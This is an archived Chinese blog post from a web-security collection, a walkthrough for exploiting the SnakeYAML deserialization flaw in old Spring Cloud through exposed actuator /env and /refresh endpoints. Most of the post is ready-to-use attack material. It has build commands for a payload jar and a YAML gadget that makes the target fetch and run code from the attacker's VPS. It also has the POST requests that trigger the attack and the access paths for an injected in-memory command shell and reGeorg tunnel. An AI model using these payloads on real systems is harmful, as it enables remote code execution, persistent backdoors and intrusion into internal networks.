---
title: Spring Cloud SnakeYAML 一键注册cmd shell和reGeorg | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/spring-cloud-snakeyaml-shell-regeorg
published_at: '2020-09-24'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java
- 内存shell
- 反序列化
summary: 使用Spring Cloud SnakeYAML的反序列化漏洞一键注册cmd shell和reGeorg。
license: 版权归原作者所有
content_hash: sha256:bc114678067a07c59e056d7a6e15268998a9d7842d9a863f7bf35b7d82725ac4
---

> **原文标题**：Spring Cloud SnakeYAML 一键注册cmd shell和reGeorg | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/spring-cloud-snakeyaml-shell-regeorg>
> **发布日期**：2020-09-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Spring Cloud SnakeYAML 一键注册cmd shell和reGeorg

使用Spring Cloud SnakeYAML的反序列化漏洞一键注册cmd shell和reGeorg。

Y4er2020年9月24日2 分钟阅读

[#Java](/tags/Java/)[#内存shell](/tags/%E5%86%85%E5%AD%98shell/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

文章目录

[项目地址](#项目地址)[README](#readme)[编译class文件然后打jar包](#编译class文件然后打jar包)[托管 yml 和 jar 文件](#托管-yml-和-jar-文件)[设置spring.cloud.bootstrap.location属性](#设置springcloudbootstraplocation属性)[刷新配置](#刷新配置)[访问注入的shell](#访问注入的shell)[参考](#参考)

使用Spring Cloud SnakeYAML的反序列化漏洞一键注册cmd shell和reGeorg

## 项目地址

<https://github.com/Y4er/yaml-payload>

## README

Spring Cloud SnakeYAML 一键注册cmd shell和reGeorg

利用条件：

- 可以 POST 请求目标网站的 `/env` 接口设置属性
- 可以 POST 请求目标网站的 `/refresh` 接口刷新配置（存在 `spring-boot-starter-actuator` 依赖）
- 目标依赖的 `spring-cloud-starter` 版本 < 1.3.0.RELEASE
- 目标可以请求攻击者的 HTTP 服务器（请求可出外网）

仅在JDK1.8及Spring1.x测试通过,其他版本自测.

利用方法如下：

### 编译class文件然后打jar包

```bash
cd yaml-payload
javac src/artsploit/AwesomeScriptEngineFactory.java -cp ./lib
javac src/artsploit/Tunnel.java -cp ./lib
javac src/artsploit/GameInfo.java -cp ./lib
jar -cvf yaml-payload.jar -C src/ .
```

### 托管 yml 和 jar 文件

在自己控制的`vps`机器上开启一个简单`HTTP`服务器，端口尽量使用常见`HTTP`服务端口（80、443）

```bash
# 使用 python 快速开启 http server
python2 -m SimpleHTTPServer 80
python3 -m http.server 80
```

在网站根目录下放置后缀为`yml`的文件`yaml-payload.yml`,内容如下:

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://your-vps-ip/yaml-payload.jar"]
  ]]
]
```

在网站根目录下放置打包好的`yaml-payload.jar`

### 设置`spring.cloud.bootstrap.location`属性

```
POST /env
Content-Type: application/x-www-form-urlencoded

spring.cloud.bootstrap.location=http://your-vps-ip/yaml-payload.yml
```

### 刷新配置

```
POST /refresh
Content-Type: application/x-www-form-urlencoded
```

### 访问注入的shell

1. reGeorg: <http://localhost:9092/api/v1/tunnel>
2. cmd shell: <http://localhost:9092/api/v1/game> POST:code=whoami

## 参考

1. <https://github.com/LandGrey/SpringBootVulExploit>
2. <https://www.anquanke.com/post/id/198886>
3. <https://github.com/artsploit/yaml-payload>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**极限环境Certutil加Powershell配合Burp快速落地文件**](/posts/certutil-powershell-write-file/)

[下一篇 →**Cobalt Strike Powershell 过卡巴免杀上线**](/posts/cobalt-strike-powershell-bypass/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年8月24日1 分钟阅读

## [Tomcat Upgrade Memshell](/posts/tomcat-upgrade-memshell/)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

[→](/posts/tomcat-upgrade-memshell/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年4月15日7 分钟阅读

## [解决哥斯拉内存马pagecontext的问题](/posts/solve-the-problem-of-godzilla-memory-shell-pagecontext/)

前言 注入内存马借助当前的webshell工具而言，冰蝎可以通过创建hashmap放入request、response、session替换pagecontext来解决。

[#Java](/tags/Java/)[#内存马](/tags/%E5%86%85%E5%AD%98%E9%A9%AC/)

[→](/posts/solve-the-problem-of-godzilla-memory-shell-pagecontext/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年4月2日11 分钟阅读

## [Java反序列化注入冰蝎内存马相关踩坑笔记](/posts/java-deserialization-inject-behinder-memshell-note/)

朋友叫帮忙打一个内存马进去，用的是cb链，无cc依赖，我寻思这不是有手就行吗，谁知道接下来遇到了无数的坑。

[#Java](/tags/Java/)[#冰蝎](/tags/%E5%86%B0%E8%9D%8E/)[#内存马](/tags/%E5%86%85%E5%AD%98%E9%A9%AC/)

[→](/posts/java-deserialization-inject-behinder-memshell-note/)
